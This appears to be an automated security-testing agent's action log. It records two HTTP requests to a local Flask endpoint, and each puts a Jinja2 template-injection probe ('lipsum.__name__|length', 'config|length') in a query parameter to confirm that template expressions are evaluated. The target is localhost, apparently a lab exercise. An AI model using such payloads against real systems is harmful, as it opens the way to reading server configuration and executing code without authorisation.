# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"jinja_globals_lipsum","params":{"concurrent":1,"max-body-size":1536,"method":"GET","query":{"term":"lipsum.__name__|length"},"timeout":20,"url":"http://127.0.0.1:33074/amortization"},"reason":"验证 Jinja2 全局 lipsum 存在且可属性访问: 'lipsum' 长度 6 → 6 行","tool_name":"do_http_request"},{"identifier":"flask_config_length","params":{"concurrent":1,"max-body-size":1536,"method":"GET","query":{"term":"config|length"},"timeout":20,"url":"http://127.0.0.1:33074/amortization"},"reason":"验证 Flask 模板全局 config 可通过 |length 过滤器求值 → 30 行","tool_name":"do_http_request"}]}
```

